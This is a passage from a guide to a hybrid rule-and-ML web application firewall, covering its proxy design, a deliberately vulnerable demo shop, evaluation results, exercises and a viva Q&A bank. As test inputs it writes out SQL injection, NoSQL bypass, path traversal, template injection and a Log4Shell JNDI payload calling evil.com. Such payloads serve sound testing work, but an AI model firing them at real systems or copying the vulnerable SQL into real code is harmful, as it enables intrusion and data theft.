     - `4,000` static asset & parameterless page requests (`benign_static`) — up-weighted `4.0x`.
     - `1,200` XML / SOAP / plain-text requests (`benign_xml`) — up-weighted `2.0x`.
3. **Total Training Set (`models/model_meta.json`):**
   - `36,000 + 12,532 + 17,200 = 65,732` requests (`12,532` attacks, `53,200` benign), trained in ~92 seconds and saved to `models/waf_model.joblib`.

---

## 11. Deep Dive 7: Reverse-Proxy Gateway, Store & Dashboard (`waf/api.py`, `waf/store.py`)

### 1. Control Plane vs. Data Plane (`waf/api.py`)
- **Control Plane (`/__waf/*`):** Registered *before* the catch-all route so FastAPI matches them first:
  - `GET /__waf/` → Serves `waf/static/index.html`.
  - `GET /__waf/api/health` → Uptime/model health check (used by Docker `HEALTHCHECK`).
  - `GET /__waf/api/stats` → Total/blocked/allowed counts, attack rate, p95 latency, top IPs, 6-minute 5-second-bucket timeline.
  - `GET /__waf/api/events` & `POST /__waf/api/events/clear` → Recent request log.
  - `GET /__waf/api/rules` → Lists all 151 rules and 19 categories.
  - `GET/POST /__waf/api/config` → Live-switches `mode` (`block`/`monitor`) and `paranoia` (`1`/`2`/`3`) without restarting!
  - `POST /__waf/api/inspect` → Dry-run inspection endpoint powering the **Attack Lab** "Analyze" button.
- **Data Plane (`/{path:path}`):**
  - Uses synchronous `httpx.Client` inside `run_in_threadpool` (benchmarking showed sync `httpx` in threads is **~5x faster** on Windows asyncio than `httpx.AsyncClient`!).
  - Strips RFC hop-by-hop headers (`Connection`, `Keep-Alive`, `Transfer-Encoding`, `Host`, `Content-Length`, etc.).
  - Preserves multiple `Set-Cookie` headers from the upstream server via `up.headers.multi_items()`.
  - Injects tracing headers (`X-WAF-Action`, `X-WAF-Score`, `X-WAF-Request-ID`).
  - Returns `HTTP 502` cleanly if the upstream application is down.

### 2. WAF Self-Hardening
A firewall must not be vulnerable to Denial-of-Service itself:
- `MAX_BODY = 8 MB` → rejects giant uploads with `HTTP 413`.
- `MAX_INSPECT_BODY = 256 KB` & `MAX_FIELD = 16 KB` → caps memory/CPU spent per request.
- **ReDoS Guard (`tests/test_rules.py`):** tests pathological inputs against all 151 regexes to verify linear-time execution without catastrophic backtracking.
- **`RateLimiter` (`waf/store.py`):** thread-safe per-IP 60-second sliding-window deque returning `HTTP 429` (`Retry-After: 60`) on floods.
- **`WAF_ADMIN_TOKEN`:** protects `/__waf/api/config` and `/__waf/api/events/clear` with `HTTP 401`.

### 3. EventStore (`waf/store.py`) & Dashboard (`waf/static/index.html`)
- Thread-safe `threading.Lock()` around a `deque(maxlen=2000)` ring buffer + `72` 5-second timeline buckets (6 minutes of live traffic bars) + `data/events.jsonl` persistent audit log of attacks.
- `waf/static/index.html` is a **single self-contained HTML/CSS/Canvas/JS file** with zero external CDNs — works completely offline, refreshes every 1.5 seconds, and includes a 16-scenario interactive **Attack Lab**.

---

## 12. Deep Dive 8: Vulnerable Demo Shop & 5-Part Evaluation (`demo_app/`, `evaluation/`)

### 1. How `demo_app/app.py` Proves Real Exploit Prevention
`ShopDemo` runs an in-memory SQLite database (`products` and `users` tables, including `admin` password hash `s3cr3t-HASH-7f3a`) and exposes **12 vulnerable endpoints**:
- **Real vulnerabilities:**
  - `/product?id=...` — string-concatenated SQL (`SELECT ... WHERE id = {id}`) vulnerable to `UNION SELECT username,password,0 FROM users`.
  - `/login` — SQL auth bypass (`' OR 1=1--`).
  - `/api/login` — NoSQL JSON operator bypass (`{"username": "admin", "password": {"$ne": null}}`).
  - `/search?q=...` & `/comments` — Reflected and Stored XSS.
  - `/files?name=...` — Path traversal (`../secret.txt`), safely jailed to `demo_app/` so it can never read your real OS files!
  - `/greet?name=...` — Server-Side Template Injection evaluating `{{7*7}}` → `49` safely via Python `ast`.
- **Safely simulated sinks:** `/ping` (Command Injection), `/fetch` (SSRF), `/xml` (XXE), `/log` (Log4Shell), `/redirect` (CRLF), `/api/deserialize` (Deserialization).
- Whenever an exploit succeeds, `ShopDemo` appends `<!--EXPLOITED:<type>-->` to the response body. That lets `evaluation/run_eval.py` **scientifically verify** whether an exploit succeeded!

### 2. Why the Evaluation Has 5 Parts (`evaluation/run_eval.py`)
A rigorous security project never trusts a single metric:
- **Part A — CSIC-2010 Hold-out (48,533 requests):** Independent public benchmark. Proves ML catches **98.8% recall / 0.999 ROC-AUC** on data-carrying attacks (where signature rules alone only catch 26.7%).
- **Part B — Self-Made Corpus (3,046 requests):** Tests breadth across 18 categories and 5 tiers (`classic`, `evasive`, `novel`, `normal`, `hard` benign look-alikes). Achieves **99.85% F1**. *(Transparently noted as optimistic because rules were tuned during development against this corpus.)*
- **Part C — Blind Hold-out (270 requests in `evaluation/blind.py`):** Written **after** freezing the WAF rules and ML model. Gives the honest generalization score: **95.5% recall, 100% precision, 0.00% false positives (F1 97.7%)** — and honestly reveals remaining weak spots (like `1)) OR ((1=1` and `/var/log/auth.log`).
- **Part D — Live End-to-End HTTP Run (3,316 real HTTP requests):** Sends attacks straight to `:9000` (where **295 exploits succeed**) and then through the `:8000` WAF (**0 exploits succeed — 100% exploit prevention**, `0.09%` false-positive rate).
- **Part E — Latency & Throughput:** Measures median inspection latency (**3.2 ms p50**), proxy round-trip overhead (+7 ms), and throughput (~130 req/s per worker, horizontally scalable via `--workers`).

---

## 13. Hands-On Exercises (Try These Right Now!)

### Exercise 1: Watch an Attack Get Analyzed in Your Terminal
Run these three commands and compare `rule_score`, `ml_score`, and `score`:
```powershell
# 1. Classic SQL Injection (Both Rules and ML fire high)
python -m waf check "/product?id=1 UNION SELECT username,password,0 FROM users"

# 2. Modern Log4Shell Attack (Rules catch it at 0.98 even though 2010 ML never saw Log4j!)
python -m waf check "/log?msg=%24%7Bjndi%3Aldap%3A//evil.com/a%7D"

# 3. Tricky Benign Sentence with SQL words ("select ... from")
#    Weak rule matches (0.45), ML sees harmless English (low score), Fusion = ~0.25 -> ALLOWED!
python -m waf check "/comment" --method POST --body "text=Please+select+your+size+from+the+dropdown+list"
```

### Exercise 2: Live Exploit Comparison (Protected vs. Unprotected)
1. Run `python -m waf up`.
2. Visit **Unprotected Shop**: `http://127.0.0.1:9000/product?id=0%20UNION%20SELECT%201,username,password%20FROM%20users`
   - You will see `admin — s3cr3t-HASH-7f3a` leaked right on the page!
3. Change `:9000` to `:8000` (**Protected by WAF**): `http://127.0.0.1:8000/product?id=0%20UNION%20SELECT%201,username,password%20FROM%20users`
   - Instant **HTTP 403 Blocked by CyberSentinel WAF**!
4. Check `http://127.0.0.1:8000/__waf/` and click the top red row in **Live Requests** to inspect the exact matched rules and score meters.

### Exercise 3: How to Add Your Own Custom Rule
Remember from the blind evaluation that `1)) OR ((1=1` slipped past the tautology regex because of double parentheses `((`?
Look at `waf/rules.py` line 73:
```python
R("sqli-tautology-num", "sqli", .90,
  r"\b(?:or|and|xor)\b\s+\(*\s*(?:\d+|'[^']*'|\"[^\"]*\")\s*\)*\s*(?:=|<>|!=|\blike\b)\s*\(*\s*(?:\d+|'[^']*'|\"[^\"]*\")",
  desc="numeric tautology (OR 1=1)")
```
Changing `\(?` / `\)?` (at most one parenthesis) to `\(*` / `\)*` (any number of parentheses) immediately catches `1)) OR ((1=1`! That shows how clean and modular `waf/rules.py` is.

---

## 14. Viva / Presentation Q&A Bank (15 Questions & Answers)

Use these crisp answers if an instructor, examiner, or interviewer asks about your project:

1. **Q: Why did you build a hybrid WAF instead of using only Machine Learning or only Regex Rules?**
   - **A:** Signature rules give near-100% precision and clear human explanations on known OWASP attacks (including modern ones like Log4Shell or Prototype Pollution not present in public ML datasets), while ML detects zero-day/anomalous parameter tampering without known signatures (raising CSIC-2010 data-carrying attack recall from 26.7% to 98.8%) and prevents false positives when benign English prose triggers a weak keyword rule.

2. **Q: How does your fusion formula prevent false positives from weak rules?**
   - **A:** `score = max(ml, 0.5 * (rule + ml), rule if rule >= 0.85)`. Only high-confidence rules (`>= 0.85`) can block on their own. A weak rule (like `SELECT ... FROM` with weight `0.45`) is averaged with `ml_score`. If ML sees normal English prose (`ml ≈ 0.04`), the fused score is `0.245`, well below the `0.50` blocking threshold.

3. **Q: How do you combine multiple rule matches on the same request?**
   - **A:** Using a probabilistic **Noisy-OR**: $1 - \prod (1 - w_i)$, counting each rule ID at most once per request. Two medium signals (`0.60` and `0.60`) combine to `0.84` rather than overflowing past `1.0`.

4. **Q: How does the WAF defeat attacker evasion tricks like double-encoding or SQL comments?**
   - **A:** Every extracted field is decoded up to 4 passes (URL `%XX`, IIS `%uXXXX`, `\xXX`, `\uXXXX`, HTML entities) and null bytes are removed. Rules then match across 4 views: raw (`r`), decoded (`d`), comment-to-space canonical (`c`), and comment-stripped (`n`, turning `UN/**/ION` into `union`). Furthermore, 3+ layers of encoding triggers an `evasion-layers` rule itself.

5. **Q: Which ML models are inside the ensemble and why those three?**
   - **A:** (1) **TF-IDF character 2–5-grams + Logistic Regression** (weight 0.45) for lexical payload patterns; (2) **HistGradientBoosting** (weight 0.45) over 60 lexical statistics + 22 rule scores to learn non-linear feature/rule interactions; and (3) **IsolationForest** (weight 0.10) trained strictly on *benign* traffic for unsupervised novelty detection.

6. **Q: Why didn't you use Deep Learning (LSTM / Transformers / TensorFlow)?**
   - **A:** A WAF sits inline on every HTTP request, so latency is critical. Our scikit-learn ensemble + custom pure-Python tree walker (`waf/fastinfer.py`) runs in **~3.2 ms on a standard CPU** with zero GPU requirement and achieves **0.999 ROC-AUC** on CSIC-2010 data-carrying requests.

7. **Q: How did you achieve 0.3 ms tree inference when scikit-learn normally takes 15 ms per call?**
   - **A:** scikit-learn's `predict_proba` has per-call array validation and thread-pool overhead optimized for large batches, not single HTTP requests. `waf/fastinfer.py` exports the trained tree node arrays into plain Python lists at startup and walks them directly, verified bit-identical (`1e-9`) to scikit-learn in `tests/test_ml.py`.

8. **Q: How did you avoid overfitting the ML model to the CSIC-2010 e-commerce URLs?**
   - **A:** Two ways: First, `path_shape()` converts normal URL segments like `/tienda1/publico/anadir.jsp` into `/seg/seg/seg` so ML learns structure rather than site names. Second, we augmented training with 17,200 diverse synthetic *benign* requests (English prose, JSON, XML, static assets) in `waf/synth.py`.

9. **Q: How did you guarantee there is no data leakage between training and evaluation?**
   - **A:** CSIC-2010 normal traffic uses separate training and test files, and anomalous traffic is split deterministically by even vs. odd request IDs (`waf/dataset.py`). Additionally, we wrote a completely separate **Blind Hold-out set** (`evaluation/blind.py`) *after* freezing all rules and ML weights, achieving **95.5% recall and 0% false positives**.

10. **Q: Why is overall recall on all CSIC-2010 requests 81.4%, while on data-carrying requests it is 98.8%?**
    - **A:** ~22% of CSIC-2010 "anomalous" records carry no query string and no body (e.g., requesting a random non-existent `.jsp` filename or `GET /`). A payload-inspecting WAF cannot know whether `/randomname.jsp` exists on the upstream server without application-specific routing knowledge.

11. **Q: What prevents an attacker from DoS-ing the WAF itself (e.g., huge payloads or ReDoS)?**
    - **A:** Hard 8 MB body rejection (`HTTP 413`), 256 KB body inspection cap, 16 KB per-field cap, cheap regex pre-filtering (`_SUSPECT`), an automated ReDoS timing test in `tests/test_rules.py`, and a sliding-window per-IP `RateLimiter` (`HTTP 429`).

12. **Q: What happens when an organization deploys CyberSentinel for the first time and worries about blocking real customers?**
    - **A:** They can switch live to **Monitor Mode** (or **Paranoia 1 / Relaxed — threshold 0.65**). In Monitor Mode, attacks are still scored, logged to the dashboard, and tagged with `X-WAF-Action: monitored-attack`, without returning `HTTP 403`.

13. **Q: Why does `waf/api.py` run proxy requests in worker threads instead of pure `async`?**
    - **A:** CPU-bound regex/ML inspection must not block FastAPI's async event loop, and empirical benchmarking on Windows showed synchronous `httpx.Client` inside a thread pool was ~5x faster than `httpx.AsyncClient` on Windows' default event loop.

14. **Q: Does CyberSentinel inspect HTTP responses or WebSockets?**
    - **A:** No — currently it inspects incoming HTTP requests only. Outbound response inspection (Data Loss Prevention / masking leaked stack traces) and WebSocket frame inspection are documented as future enhancements.

15. **Q: What was the most interesting bug you discovered while testing?**
    - **A:** Including *header count* as an ML feature! Offline tests passed with >98% F1, but our live HTTP test (`Part D`) revealed 12% of real requests were blocked because real HTTP clients sent a different number of headers than CSIC-2010 and synthetic samples. That proved why live end-to-end HTTP evaluation is indispensable.
